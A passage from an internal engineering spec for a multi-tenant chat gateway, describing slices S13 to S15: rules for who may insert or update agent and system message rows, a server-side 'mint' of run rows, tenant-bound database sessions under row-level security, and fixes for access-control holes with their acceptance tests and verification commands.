   upsert keeps a stored value with `COALESCE`, so the first writer sets it.
3. **The seal.** A fold write sets `run_final_at = now()` on an insert and on
   an update. A client write never sets it.
4. **The `WHERE`.** The stored kind is `author_kind`. When it is NULL, the
   role `assistant` is an agent row, the role `system` is a system row, and
   every other role is a human row.
   - Human row: the S12 rule, unchanged.
   - Agent row, a fold write: it passes when the stored `run_member_email` is
     NULL or equals the incoming value, with case ignored.
   - Agent row, a client write: it passes only when `EXCLUDED.author_kind` is
     `agent`, `run_final_at` is NULL, and the stored `run_member_email` equals
     the incoming value, with case ignored. A NULL run member lets only the
     fold update the row.
   - System row: no write passes.
5. **The author `CASE`.** The fold arm has no kind test now, because the
   `WHERE` lets the fold reach agent rows only. It keeps
   `EXCLUDED.author_email IS NOT NULL`, and the `ELSE` arm is unchanged.
6. **The declined ids.** The SQL ends in `RETURNING id`. `_upsert_messages`
   returns the ids that got no row back, in request order.
7. **The response.** `save_messages` answers
   `{"ok": true, "saved": <rows written>, "unchanged": [<ids>]}` with status
   200.
8. **The fold.** When the server declines its write, the fold logs
   `chat_fold.persist_declined`. It still returns the folded message, and it
   never raises.

### 19.4 Rules

1. Only the run changes an agent row. A member who did not start the run
   cannot change it. That includes a room owner.
2. The seal is final for clients.
3. An agent row with a NULL run member takes the fold only. That covers
   legacy rows and rows that old code writes during the deploy.
4. No writer may update a system row. S13 let a client INSERT one. S14
   takes that away (§20.4 rule 8).
5. A declined write is not an error. The status is 200, and `ok` is true.
6. `authority` keeps its `COALESCE`.
7. S13 adds no flag and no route, and one migration.
8. S13 updates the rule in the comment above `_MESSAGE_UPSERT_SQL`, in item
   3 of `apps/services/gateway/AGENTS.md` and in §18.4.
9. **The fold id of a run with no `assistant_message_id` is server-only**
   (fix round 1). `/agent/run/stream` gets it from `fold_message_id` in
   `routes/agent.py`, once for each run, as `assistant-{thread}-{uuid4}`.
   No event and no response carries it. The old fallback was
   `assistant-{thread}-{run_id}`, and RUN_STARTED publishes `runId` to the
   room. So a member could insert that id first, become its run member, and
   make the `WHERE` decline the real fold for good. The Next chat always
   sends its own id, so the fallback serves API and automation callers only.

### 19.5 Acceptance — S13

1. R8 tests in `test_rooms.py`, through the real `_save_as` handler, the
   upsert as the fold calls it, or the real fold call:
   - Alice starts a run, and Bob saves the agent row. The content does not
     change, and `unchanged` holds its id. Bob owns the room.
   - Alice saves her own agent row before the fold. The content changes.
   - After the fold, a save by Alice with older content leaves the fold's
     content.
   - A fold with the starter Bob on a row whose run member is Alice does not
     change it. The real fold call logs `chat_fold.persist_declined` and
     returns the folded message.
   - A client save does not change an agent row with a NULL run member. The
     fold does, and it sets `run_member_email`.
   - A human save by Alice on the id of her own agent row does not change it.
   - A client save on a system row does not change it. A new system row
     still inserts.
   - The fold on a legacy system row keeps its content and its
     `author_email`. `test_the_fold_keeps_a_legacy_system_row` replaces
     `test_the_fold_keeps_the_author_of_a_legacy_system_row`.
   - `test_an_agent_turn_still_updates_by_checkpoint_and_by_fold`: the server
     declines the checkpoint from Bob, and the fold by Alice takes.
2. The `_save_as` response holds `ok` true, `saved`, and `unchanged` with the
   right ids in request order.
3. `test_chat_message_upsert.py` passes, with `actor_email` on both writes.
4. The other S12 tests pass unchanged, and
   `test_only_the_fold_passes_author_from_run` still passes.
5. `entityPillsAuthor.test.ts` and `assistantCheckpoint.test.ts` pass
   unchanged.
6. `test_migration_prefixes.py` passes. The ladder applies the migration,
   and two more replays of the file give no error.
7. Five mutations each turn a test red: no run-member check, no seal check,
   the fold let through on a system row, the fold let through with another
   starter, and an `unchanged` that is always empty.
8. Fix round 1, R8: a member inserts a reply under the old
   `assistant-{thread}-{run_id}` id before the fold. The fold then writes
   the id from `fold_message_id`, and the real reply is stored.
   `test_a_run_with_no_message_id_cannot_be_preempted` is the fence. A
   `fold_message_id` that returns a predictable id turns it red. A source
   test checks that the route calls the helper once.
9. The migration sets `lock_timeout` to `5s` before its `ALTER`.

### 19.6 What S13 does not do

- `_attribute` still takes the claim of an agent turn from the body when it
  INSERTS a new row. So a member can make a new row that names an agent or a
  system summary. S14 closes this (§20): no client inserts an agent row or a
  system row now.
- The server mints no row id when the caller sends one. A member who knows
  that id before the first checkpoint of the run can insert first. The fold
  then declines, and the reply of the real run is not stored. The Next chat
  mints its id with `nanoid()` in the browser of the sender, so another
  member does not see it before the run. A caller that sends no id gets a
  server-only id (§19.4 rule 9).
- Before the fold, a second tab of the same member can write older content.
- The LiteLLM and batch paths have no fold, so their rows never seal. Since
  S14 the browser save of a LiteLLM reply is declined (§20.5, D-PM-39).
- S13 does not change the translator, the browser or the stream. Nothing in
  the browser reads `unchanged` yet.

### 19.7 Verification

```bash
# R8: a real Postgres, with the ladder applied. Set both variables.
export DATABASE_URL=... TENANT_LADDER_DATABASE_URL=...
uv run pytest tests/unit/test_rooms.py tests/unit/test_chat_message_upsert.py \
  tests/unit/test_chat_hardening.py tests/unit/test_migration_prefixes.py \
  tests/unit/test_tenant_coverage.py -q -rs
uv run pytest evals/trajectories/test_chat_fold_trajectory.py -q
G=apps/services/gateway/gateway
uv run ruff check $G/routes/chat.py $G/chat_fold.py
uv run mypy $G/routes/chat.py $G/chat_fold.py
cd workbench/control_plane && npx tsc --noEmit
npx vitest run src/components/entityPillsAuthor.test.ts \
  src/lib/assistantCheckpoint.test.ts
npx vitest run
```

The `-rs` output must show no R8 skip. With `DATABASE_URL` set,
`test_tenant_coverage.py` has two tests that fail by construction on a fresh
ladder. `.github/workflows/pr-check.yml` records why, and they are not S13's.

---

## 20. No forged agent rows (S14)

**Status: BUILT 2026-09-28.** The spec-auditor cleared the scope on
2026-09-28 (GO-NARROWED with option A, against origin/main `2020af8d`). S14
closes the first residual in §19.6. `groups_sessions_authority.md` §4 links
here.

### 20.1 The answer

Only the server creates an agent row or a system row. A client may update an
agent row that the server created, under the S13 rules. A client may not
insert one. The gateway creates the agent row of a run before it opens the
stream.

### 20.2 What exists

1. **`_attribute` takes an agent author from the body on an insert.** Before
   S14, a client write with the role `assistant` made a new agent row. The
   kind `agent` did the same. That row named any agent (`_attribute`).
2. **Any sender could insert an agent row or a system row.** Both reach the
   model context of every other member. `acb_llm/context.py`
   `assemble_run_context` keeps the roles `user`, `assistant` and `system`
   in the history that it gives the model.
3. **Three writers reached the row.** They were the translator checkpoints
   (`route.ts` `persistAssistantMessage`), the fold
   (`chat_fold.persist_final_assistant_message`) and the browser
   (`sessions.ts` `saveMessages`).
4. **The browser never saves a streaming agent row.** `saveMessages`
   filters out an `assistant` row while `streaming` is true. So during a run
   the translator and the fold are the only writers of the agent row.
5. **No server writer of system rows exists.** The browser saves the
   compaction summary (`compact/route.ts`, the id `compact-<ms>`) and other
   system rows. The gateway writes none.

### 20.3 What S14 builds

1. **The mint.** `run_agent_stream_endpoint` in `routes/agent.py` calls
   `_mint_run_row` once. The call comes after
   `_refuse_if_another_run_is_active`, so a steered or refused turn mints
   nothing. It comes before `StreamingResponse`. `_mint_run_row` calls
   `_ensure_session`, then `_upsert_messages` with `mint=True`. The row id
   is `_persist_message_id`, and the content is empty. The author is the
   agent that runs. The run member is the starter, in lower case.
2. **The mint never updates.** The `WHERE` of the update starts with
   `NOT CAST(:mint AS boolean)`. When a row with that id exists, the mint
   changes nothing, even the reply of the caller.
3. **The mint is best effort.** On a failure it logs `agent.mint_failed`,
   and the run goes on. The fold then inserts the row at the end.
4. **The insert guard.** The `INSERT` is a `SELECT` with
   `WHERE CAST(:may_insert AS boolean) OR EXISTS (...)`. `_upsert_messages`
   sets `may_insert` for a human row, for the fold (`author_from_run`) and
   for the mint. `unchanged` names a declined insert. `VALUES` coerced
   each parameter to its column type and a `SELECT` does not, so each
   parameter has a `CAST`. The R8 tests prove the types.
5. **One new keyword, `mint`.** Only `routes/agent.py` passes it. The fold
   keeps `author_from_run=True`, and it may still insert.
6. **An empty row stays hidden.** `_get_messages` omits an agent row with no
   content, no tool events, no custom events and no reasoning. The filter is
   in the SQL, so a `LIMIT` does not count the hidden row.
7. **Three roles only** (fix round 1). `MessageRecord.role` is
   `Literal["user", "assistant", "system"]`, so the route answers 422 for
   any other value. `_attribute` treats only the role `user` as a human
   turn. The browser draws every other role as an agent reply. So a role
   such as `tool` or `Assistant` would pass as one. The
   `chat_message` CHECK already refused these values, but as a 500 for the
   whole batch.
8. **`_ensure_session` raises no role** (fix round 1). The mint calls it at
   every run start. It adds the owner row only for the creator of the
   session (`chat_session.user_id`). Since round 2 it also needs a room
   with no participant row yet. An owner may remove the creator, and a
   later run of the creator must not give the role back. It adds the `primary`
   agent row only when the room has no `primary` agent. A browser-created
   session
   still gets both on its first run, because `_upsert_session` makes
   neither. The fold calls the same helper, so the fix covers it too.
9. **The first content sets the time** (fix round 1). The mint stamps the
   server clock at request time, and the prompt carries the browser clock.
   While the stored content is empty, a write that passes the `WHERE` moves
   `timestamp_ms` forward to its own value. The first checkpoint then sets
   the time, as it did before S14.
10. **The mint is bounded** (fix round 1). `_mint_run_row_bounded` waits
    `_MINT_TIMEOUT_S` (2 seconds) at most. On a timeout it logs
    `agent.mint_failed` with the reason `timeout`, and the run goes on.

### 20.4 Rules

1. **Only the server inserts an agent row or a system row.** The mint and
   the fold are the server. A client inserts a human row only.
2. **The mint names the agent.** Its author is the agent that runs, from
   `_address_agent`. Its run member is the member who started the run.
3. **Client updates keep S13.** A client may update an agent row only as the
   run member and before the seal. §19.4 rules 1 to 3 are unchanged.
4. **A decline is not an error.** The status is 200, and `ok` is true. The
   id is in `unchanged`.
5. **One data migration, no flag and no route.** S14 changes SQL
   statements and adds one call on an existing route. Round 4 adds one data
   migration, 221 (§20.3 rule 14). It adds no column and no table.
6. **No change in Next.** The Next chat already sends the id that the
   gateway mints, as `assistant_message_id`. The only Next edit is the
   LiteLLM comment in `sessions.ts` `saveMessages`.
7. **The fold id rule stays.** §19.4 rule 9 is unchanged.
8. **§19.4 rule 4 changes.** A client may not insert a system row now. No
   writer updates one.
9. **The docs.** S14 updates §19.6, item 3 of
   `apps/services/gateway/AGENTS.md`, `groups_sessions_authority.md` §4, the
   comment above `_MESSAGE_UPSERT_SQL`, and the `MessageRecord` and
   `_attribute` docstrings.
10. **A run start never changes the roles of the room.** Only the creator of
    a session gets an owner row from `_ensure_session`, and a room keeps one
    `primary` agent. A member who reaches the room through a group or an org
    grant stays at that role when she starts a run.
11. **The creator owns only a room with no participant row** (round 3).
    `resolve_room_access` gives the owner role to `chat_session.user_id`
    only when the session has no participant row at all. That covers a
    legacy session and a browser-created session before its first run. A
    room with any membership resolves from its rows and grants only. So
    when an owner removes the creator, the removal holds.
12. **The first add keeps the creator.** In a session with no participant
    row, the creator can invite only through the fallback in rule 11. So
    `_add_participant` writes her owner row first, in the same transaction.
13. **The other creator checks follow rule 11.** `SESSION_VISIBLE_SQL`
    (the session list, a rename, the history read and the active list),
    `_delete_session` and `_upsert_session` take the creator arm only while
    the room has no participant row. `_thread_owner_ok` and the cancel
    check go through `resolve_room_access`, so they follow it with no
    change.
14. **Migration 221 makes rule 11 safe to ship** (round 4). Before S14,
    every creator was an owner with no row. Live sessions can hold rows for
    guests and none for the creator:
    - a chat shared before its first fold, because the old
      `_add_participant` inserted only the guest
    - a LiteLLM chat that never folds, which the creator then shared
    - a session whose fold failed, which the creator then shared

    Rule 11 alone would lock each of those creators out on the deploy.
    `infra/postgres/221_chat_session_creator_owner_backfill.sql` inserts
    (session, creator, `owner`) for every session whose `user_id` is an
    email, with `ON CONFLICT DO NOTHING`. The deploy applies it before the
    restart (R6). So every creator keeps the access that main gives today.
    That includes a creator whom an owner "removed", because main never
    enforced a removal. From the deploy on, a removal holds. A demoted
    creator keeps her role, and a `user_id` that is not an email gets no
    row. Under FORCE RLS the file binds each tenant in turn and copies the
    `organization_id` of the session.
15. **`isOwner` is the caller's own role** (round 4). The session list sets
    it when the caller's participant row says `owner`, or when the caller
    created a session that has no participant row. One `LEFT JOIN` on the
    participant key gives the role, so the list makes no query for each
    row.
16. **A creator whose `user_id` is not an email keeps the fallback in every
    room** (round 5). Such an id is `'default'`, which the chat uses when a
    caller has no email. It is outside the participant grammar:
    `routes/rooms._valid_subject` takes an email, `group:<slug>` or `org`,
    and the authority fold skips any other subject. So no owner row can
    stand for it, and no owner can remove it. Rules 11, 13 and 15 apply the
    "no participant row" test to an email creator only. Migration 221 and
    the first-add owner row keep their filter on `@`, and `_ensure_session`
    keeps its own. So a non-email creator keeps the owner role that main
    gives it, before and after the deploy.

### 20.5 What stops working (D-PM-39)

The owner decided this on 2026-09-28: ship the security fix now, and let a
later slice give these rows a server writer.

1. **A LiteLLM reply stays in the browser.** A reply from a Tier model or a
   Gemini model on the general chat has no server writer. The browser save
   of it is now declined. The default model, `auto`, runs through
   `/agent/run/stream`, so it is not affected.
2. **A compaction summary stays in the browser.** It is a system row, and
   the browser save of it is now declined. So a second device has no
   compaction checkpoint, and it compacts the conversation again.
3. **A reconnect with no local row writes no duplicate.** `useAgentChat.ts`
   makes a new placeholder id when no agent row survived a reload. Before
   S14 the browser saved that row beside the row of the fold. Now the
   server declines it.
4. **The fallback id of the translator writes no duplicate.** When the
   browser sends no id, `route.ts` makes `assistant-{thread}-{ms}` for its
   checkpoints, and the gateway folds a different id. Before S14 the server
   stored both rows. Now the server declines the checkpoint insert.
5. **The batch path is not reachable from the chat.** The legacy batch path
   in `route.ts` (`/agent/run`) has no fold and no mint. The chat does not
   send a turn to it.

### 20.6 Acceptance — S14

1. R8 tests in `test_rooms.py`, through the real `_save_as`, the real mint
   (`_mint_run_row`) and the upsert as the fold calls it:
   - Bob saves a new `assistant` row that names `projects-assistant`. No
     row exists, and `unchanged` holds its id.
   - Bob saves a new row with the role `user` and the kind `agent`. No row
     exists.
   - Bob saves a new system row. No row exists, and `unchanged` holds its
     id.
   - Alice starts a run. The mint makes the row with empty content, the
     agent as its author, and Alice as its run member.
   - A checkpoint by Alice on the minted id changes the content. A
     checkpoint by Bob does not.
   - The fold on the minted row takes it and seals it.
   - When the mint failed, the fold inserts the row.
   - The mint on an existing id changes nothing, for a human row, a system
     row, another member's agent row and Alice's own reply.
   - A reader does not see an empty minted row. A reader sees it after a
     checkpoint.
   - A new human row still inserts, and Alice still updates her own human
     row.
   - Fix round 1: the roles `tool`, `Assistant`, `system ` and `developer`
     each get 422 and no row, through the real handler behind FastAPI. A
     `user` row still inserts.
   - Fix round 1: a member who reaches the room through a group starts a
     run and gets no owner row. The fold gives none either. A run of a
     second agent adds no second `primary` agent row.
   - Fix round 1: the mint on a new session id creates the session, the
     owner row and the `primary` agent row. A checkpoint by the starter
     lands. A browser-created session gets both rows on its first run.
   - Fix round 1: a prompt at T, with the server clock two seconds behind,
     sorts before its reply after the first checkpoint.
   - Fix round 1: a slow mint returns after the timeout and logs the reason
     `timeout`.
2. The S13 tests pass, with the seeding moved to the mint.
   `test_no_client_inserts_or_updates_a_system_row` replaces
   `test_a_client_inserts_a_system_row_and_never_updates_one`.
3. A source test: only `routes/agent.py` passes `mint=True`, and the route
   mints once, after `_refuse_if_another_run_is_active`.
   `test_only_the_run_route_mints_and_only_after_the_refusal` is the fence.
4. `test_chat_message_upsert.py` seeds through the mint and passes.
   `test_chat_fold_trajectory.py` passes, except
   `test_detached_run_persists_final_message`, which also fails on main for
   an environmental reason. `entityPillsAuthor.test.ts` passes.
5. Five mutations each turn a test red:
   - the guard lets a client insert an agent row
   - the guard lets a client insert a system row
   - a mint updates a row
   - the mint comes before the steer or refusal check
   - the reader sees an empty minted row

   Fix round 1 adds six more, and each turns a test red:
   - `role` goes back to `str`
   - the owner row goes in on an existing session
   - a second `primary` agent row goes in
   - the timestamp rule is removed
   - the mint has no timeout
   - the mint does not call `_ensure_session`

   Round 2 adds one more. The owner insert without its `NOT EXISTS` turns
   `test_a_removed_creator_does_not_win_owner_back_by_a_run` red. In that
   test Bob removes Alice, the creator. Alice then runs through a group,
   and she gets no owner row.

   Round 3 adds these R8 tests:
   - Bob removes Alice, and she has no group grant. She resolves with no
     role and no access. The session list, a rename, a session upsert and
     a delete by her all do nothing.
   - Bob removes Alice, and she is in a group of the room. She resolves as
     `member`.
   - A legacy session with no participant row is still its creator's.
   - A browser-created session that Alice shares before her first run gets
     her owner row first, and she keeps `owner`.
   - The verifier's case: Bob saves a new `assistant` row with the kind
     `human`. No row exists, and `unchanged` holds its id.

   Round 3 adds six mutations, and each turns a test red:
   - the unconditional creator fallback
   - the creator arm of `SESSION_VISIBLE_SQL` with no `NOT EXISTS`
   - the creator arm of `_delete_session` with no `NOT EXISTS`
   - the creator arm of `_upsert_session` with no `NOT EXISTS`
   - no creator owner row before the first add
   - `_attribute` treats an `assistant` row with the kind `human` as human

   Round 4 adds these R8 tests:
   - A session holds a row for Bob and none for Alice, its creator. After
     221, Alice resolves as owner and sees the session in her list.
   - A creator demoted to `member` stays `member`.
   - A `user_id` that is not an email gets no row.
   - 221 runs twice with no error and no change. The ladder applies it too,
     and `test_migration_prefixes.py` passes.
   - `test_chat_creator_owner_backfill.py` builds the four `generated/`
     phases and runs 221 as a role that cannot bypass RLS. Two orgs each
     get their creator row, with the right `organization_id`.
   - `isOwner` is false for a demoted creator, true for an owner who did not
     create the room, and true for the creator of a room with no rows.

   Round 4 adds three mutations, and each turns a test red:
   - 221 inserts no creator row
   - 221 does not bind the tenant
   - `isOwner` goes back to `r.user_id == user_id`

   Round 5 adds two R8 tests:
   - The verifier's case C: `'default'` creates a session with no row and
     adds Bob. `'default'` stays owner, and Bob is a member.
   - 221 on a session with rows [bob] and the `user_id` `'default'`:
     `'default'` still resolves as owner, and 221 writes no row for it.

   Round 5 adds three mutations, and each turns a test red. Each one drops
   the exemption for a non-email creator, which puts the `@` filter back:
   - in `resolve_room_access`
   - in `SESSION_VISIBLE_SQL`
   - in `isOwner`

### 20.7 What S14 does not do

- The run member can still write any content in her own reply until the
  seal. A per-run token for the translator is a later slice.
- No server writer exists for a LiteLLM reply or a compaction summary yet.
- ~~The first checkpoint takes its timestamp from the clock of the Next
  server, and the prompt takes the browser clock. A browser clock that runs
  more than the time to the first checkpoint fast can still sort the reply
  before its prompt.~~ Task 4146 closed this on 2026-11-28 (§20.9).
- Two members can start their first runs at the same instant on a session
  with no `primary` agent. Each run can then insert a `primary` row. The
  reviewer accepted this (round 2, P3).
- `isOwner` reads the caller's own participant row. An owner role that
  comes only through a group subject does not set it. It is a display flag,
  and the server checks every act.
- A mint that times out can still finish later in its thread. It only
  inserts, so it changes no row that the fold wrote first.
- A run that `SupersedeRefused` stops inside the stream leaves an empty
  minted row. The reader does not see it.
- Nothing in the browser reads `unchanged` yet.

### 20.8 Verification

The §19.7 set, with both database variables, plus these:

```bash
uv run pytest tests/unit/test_run_agent_stream_e2e.py \
  tests/unit/test_agent_run_identity.py \
  tests/unit/test_org_access_control.py \
  tests/unit/test_chat_creator_owner_backfill.py -q -rs
G=apps/services/gateway/gateway
uv run ruff check $G/routes/chat.py $G/chat_fold.py $G/routes/agent.py
uv run mypy $G/routes/chat.py $G/chat_fold.py $G/routes/agent.py
```

The `-rs` output must show no R8 skip.

### 20.9 A reply never draws above its prompt (task 4146)

**Owner report, 2026-11-28.** On production, a reply drew ABOVE the prompt
that it answers. The saved rows were in the right order. The browser
flipped them.

**The cause on the client.** The history load on open replaced the thread
with a snapshot that it read before the gateway saved the prompt. It kept
only the live reply, so the prompt left the screen. The recovery poll then
appended the prompt after the reply. The re-attach appended its rows too,
and it chose them by a mix of browser and server clocks.

**The client rule.** `src/lib/chatOrder.ts` is the one merge of server rows
into a chat. The poll, the re-attach and the history load call it.

1. The server's order wins for each row that the server returned. A new
   row goes after its nearest server predecessor in the list, else before
   its nearest server successor.
2. No merge compares a timestamp or an id.
3. A local row that the server does not know keeps its place. The history
   load keeps the turn in flight and each row that has not reached the
   server yet.
4. The content of a row only grows, as the poll did before.

**The server rule.** The saved order must not depend on the browser's
clock.

1. `prompt_to_save` keeps the browser's stamp only when it is not after
   the server's clock.
2. The mint stamps the reply one millisecond after its prompt at least
   (`_mint_stamp`). Two rows of one millisecond then never let a random id
   decide.
3. `save_messages` caps each client stamp at the server's clock. Without
   this cap, the browser's save of a reply kept a fast stamp, and the next
   prompt sorted above that reply. Rows that are ahead in one save keep
   their order, 1 ms apart (task 4207).
4. A new prompt, a steer and a minted reply sort after every row of their
   chat (`_newest_stamp`, `_prompt_after`). This covers a slow browser
   clock, and a row that code from before this fix saved with a fast
   stamp. The read shares the mint's time budget, and a failed read keeps
   the stamps of items 1 and 2.

**Not done.** When the run route's save of the prompt fails, the browser
saves the turn later. That stamp has the cap of item 3, and no floor.

**Fences.** `workbench/control_plane/src/lib/chatOrder.test.ts` and
`tests/unit/test_chat_prompt_saved_at_start.py` (R8). The fence of the cap
in item 3 is in `tests/unit/test_rooms.py` (R8):
`test_the_reply_sorts_after_its_prompt_when_the_browser_clock_is_fast`.

## 21. Chat is saved on production (S15)

**Status: BUILT 2026-09-29, with fix round 1 (§21.11, §21.12). H-201 part 1
BUILT 2026-09-30 (§21.13). §21.18 BUILT 2026-10-09.** This slice repairs a live defect in production.
A read-only diagnosis of production on 2026-09-29 is the audit
(GO-NARROWED). `chat_message` had never held a row in production, so every
member's chat history lived only in one browser.

### 21.1 The answer

Three defects stopped every chat save. Each one alone was enough.

1. The BFF sent a JSON body as `text/plain`, and the gateway answered 422.
2. Every chat write opened an unbound session, and FORCE RLS refused it.
3. The browser then wrote the empty server answer over its own cache.

S15 repairs all three. The tenant bind also closes a hole in room access,
so the bind of `_load_room` ships in the same change as the write fix.

### 21.2 Defect 1 — the 422 on every browser save

- **What.** The nine BFF routes below sent `headers: await gatewayHeaders()`
  with a string body and no content type. For a string body, Node's `fetch`
  sends `text/plain;charset=UTF-8`. FastAPI does not parse that body as
  JSON. An endpoint that takes a list answers 422 with `list_type`.
- **Evidence.** On production, `POST /chat/sessions` answered 422 twelve
  times in twelve. The messages save answered 422 on every call.
- **The routes.** `api/chat/sessions/route.ts`, and under
  `api/chat/sessions/[sessionId]/` the routes `messages`, `agents`,
  `participants`, `participants/[subject]`, `presence` and `room`. Also
  `api/observability/avatars/generate` and `api/observability/avatars/[name]`.
- **Since when.** Commit `e92d0620` (2026-07-30, "A bearer never leaves
  without an identity") removed the local `"Content-Type": "application/json"`
  from these routes.
- **The repair.** `gatewayFetch` now supplies `Content-Type:
  application/json` for a string body that names no content type
  (`withJsonContentType`, rule 10 in `lib/gatewayFetch.ts`). An explicit
  content type always wins. A FormData body stays as it was, so `fetch` still
  sets the multipart boundary. The nine routes also set the header
  themselves.

### 21.3 Defect 2 — an unbound tenant on every chat read and write

- **What.** Every helper in `gateway/routes/chat.py` opened
  `acb_graph.get_session()`. `acb_graph/db.py` documents it as "Unbound —
  binds NO `app.tenant_id`". `gateway/rooms.py` `_load_room`, the room
  routes, the fold, the mint, `run_trace.record_run_trace` and
  `blob_store.put_file` did the same.
- **Why it fails.** In production the chat tables are FORCE RLS, and
  `organization_id` is `NOT NULL DEFAULT
  current_setting('app.tenant_id', true)::uuid`. A fresh backend has no
  setting, so the default is NULL and the row is refused. A pooled backend
  that once ran `set_config(..., true)` keeps `''`, and the write fails with
  `invalid input syntax for type uuid: ""`.
- **Evidence.** `chat_message` held zero rows, so every GET answered `[]`.
  `run_trace.record_failed` fired 52 times and `agent_run` held zero rows.
  `agent_blob` held zero rows. `ACB_GRAPH_TENANT_BIND=true` was set on the
  box, but no chat path read it.
- **The repair.** Each helper takes an `organization_id` argument and opens
  `acb_graph.tenant_session(organization_id)`. A route handler passes
  `user.organization_id`, which the server resolves from the authenticated
  identity. `routes/agent.py` passes the tenant that it already resolves for
  the detached run to the mint, the fold, the room checks and the history
  loader. `main.py` passes it to its fold. `blob_store` takes an explicit
  tenant, or else the tenant bound on the caller's frame.

### 21.4 The security case — the room answer

Under the unbound read, `_load_room` found no row for any session id. "No
row" resolves to `_unsaved_thread()`, and that is owner access. So once the
writes worked, any member could read and write any room in their own org.

So the bind of `_load_room` is part of this slice and not a
follow-up. Every caller of `resolve_room_access` passes the tenant. The
callers are `routes/chat.py`, `routes/rooms.py`, `routes/memory.py` and, in
`routes/agent.py`, `_resolve_room`, `_thread_owner_ok` and
`_thread_control_ok`.

### 21.5 Defect 3 — the browser cache is wiped

`fetchMessagesFromDb` in `lib/sessions.ts` wrote the server answer over the
localStorage cache on every full fetch. The server answered `[]`, so each
page load erased the member's only copy. An empty server answer no longer
replaces a non-empty cache. The function then gives back the cache.

### 21.6 Why no test caught it

- The test database is the ladder only. It has no generated tenancy phases,
  so it has no RLS, and an unbound write succeeds there. The R8 suites for
  chat ran green against a shape that production does not have.
- Both clients hide every error. `sessions.ts` sends each save with
  `.catch(() => {})` and never reads the status, so a 422 looks like
  success. The fold, the mint and the run trace log a warning and go on.
- No check read production after a deploy. Nothing asked "is there a row".

### 21.7 Rules

1. A chat, room, run or blob helper opens `acb_graph.tenant_session`. It
   never opens `get_session()`. The fence is
   `test_rooms.py::test_no_chat_or_room_path_opens_an_unbound_session`, which
   reads the source and cannot skip.
2. The tenant is a required argument with no default. Seven functions
   take it so: `resolve_room_access`, `_upsert_messages`, `_ensure_session`,
   `_get_messages`, `persist_final_assistant_message`, `record_run_trace`
   and `_mint_run_row`. The same test checks each signature.
3. The tenant comes from the server-side identity or from the run. It never
   comes from the request body, a header or a query (R5).
4. With no tenant a helper fails closed. `tenant_session` raises
   `TenantUnbound`. The room answer is then `_undecidable()`, which denies.
   Nothing falls back to an unbound session.
5. A string body to the gateway goes out as JSON. The fences are
   `gatewayFetch.test.ts` (rule 10) and `gatewayBodies.test.ts`. The second
   one reads every `app/api/**/route.ts`. It fails on a call that sends
   `body: JSON.stringify(...)` with no JSON content type.
6. An empty server answer never replaces a non-empty chat cache. The fence
   is `lib/sessions.test.ts`.

### 21.8 Acceptance — S15

1. R8, in `tests/unit/test_chat_write_under_rls.py`, on the H3 phase-4
   catalog as its NOSUPERUSER NOBYPASSRLS role, with one fresh backend per
   session. It reuses the `promoted` and `app_engine` fixtures. It does not
   patch `get_session`.
   - An unbound write is refused, on a fresh backend and on a pooled one
     with the production error. These two tests record the cause.
   - A new session from `_upsert_session` and from `_ensure_session` lands,
     stamped with the member's org. No tenant raises and writes nothing.
   - The browser save through the real handlers lands and reads back.
   - The `sessions.ts` body sent as `text/plain` gets 422, and as JSON 200.
   - Org B does not see org A's session or message.
   - 🔴 Bob is in org A and is not in Alice's private room. He gets no role,
     cannot read, gets 403 on a save, and no row lands. Alice is the owner.
   - No tenant gives a refusal, never the owner answer.
   - The mint lands. The fold lands, seals the row and writes the
     `agent_run` row. A run trace lands. A blob put lands and reads back.
2. The ladder-shape suites still pass: `test_rooms.py`, the S13 and S14
   tests in it, `test_chat_message_upsert.py`,
   `test_resolve_agent_for_run.py` and the blob store suites.
3. Mutations. Each one fails at least one test:
   - one chat helper back to `get_session()`
   - `_load_room` back to `get_session()` (Bob becomes the owner)
   - the content-type default removed from `gatewayFetch`
   - the cache overwrite restored
4. The smoke check `scripts/smoke_chat_persist.py` and the alarm
   `scripts/alarm_chat_persist.sh` exist and are documented (§21.10).

### 21.9 What S15 does not do

- **The other unbound readers.** Some modules still open `get_session()` on
  a FORCE-RLS table outside the chat save path. They are `routes/workspace.py`,
  `acb_skills/history_tools.py`, the `dynamic_agents` and `pending_commit`
  reads in `routes/agent.py`, `routes/observability.py`,
  `routes/integrations.py`, `routes/integrations_skills.py`,
  `routes/debug.py`, `action_broker/broker.py` and `acb_skills/loader.py`.
  H-201 carries each one with its verdict.
- **The access-request knock.** `acb_auth.access` records an unprovisioned
  sign-in into `access_request`. It resolves the org from the email domain
  and has no tenant yet, so it is not the same one-line pattern. H-201 names
  it.
- **The save race.** Fix round 1 added one retry (§21.12). The upsert and
  the first save still leave the browser in parallel.
- **`/chat/active-sessions`.** Its Redis scan is not tenant-prefixed. A
  thread of another org has no visible row, so it can appear as "unknown".
  H-201 names it.
- **`record_message_feedback`.** Its audit event carries no organization,
  so `acb_audit` files it under the operator org.
- **`write_artifact`.** The agent's own blob mirror takes the tenant bound by
  the run. It passes no explicit one. The executor's shared
  `_WRITE_ARTIFACT_CONTEXT` dict is not per run, so it is the wrong place for
  a tenant.
- **Deploy wiring.** S16 wires the smoke check into `deploy.yml` (§21.10).
  The alarm stays manual, and §21.10 gives the reason.
- **A member with no organization.** Such a member now gets no chat
  persistence and no room access, where before the ladder shape let the
  write through. That is the fail-closed rule.

### 21.11 Fix round 1 — a session of another tenant is not a new thread

The reviewer found a P0 in the first build of S15. Under FORCE RLS, a
session of ANOTHER tenant reads as "no row". `_load_room` returned `None`
for it, and `resolve_room_access` turned `None` into `_unsaved_thread()`,
which is owner access.

The stream relay keys a run by the bare thread id
(`orchestrator/stream_relay.py`). So a member of org A who held an id of
org B could follow B's run, cancel it and steer it. That member could also
attach rows to B's session id. The unique index on `chat_session.id` and the
`chat_message` foreign key both ignore RLS.

**The repair.**

1. Migration 222 adds `public.chat_session_exists(p_id text) RETURNS
   boolean`. It is the first SECURITY DEFINER function in the ladder. It
   returns one bit across tenants and never a row or an org id. It sets
   `search_path = pg_catalog, pg_temp`, and it names `public.chat_session`
   in full.
2. FORCE RLS binds the owner too, unless the owner is a superuser or
   BYPASSRLS. So the function returns NULL when its owner cannot see through
   RLS on a table with RLS. The gateway reads NULL as "cannot tell" and
   denies. Measured on production on 2026-09-29: `postgres` owns
   `chat_session` with `rolbypassrls = t`.
3. The migration revokes EXECUTE from PUBLIC, and from `anon`,
   `authenticated` and `service_role` by name. Supabase gives a new function
   to those three, and PostgREST publishes it as an RPC. It grants EXECUTE to
   `acb_app` only.
4. `rooms.session_exists_anywhere` calls the function in the caller's
   bound session. `_load_room` asks it when the bound read finds no row. An
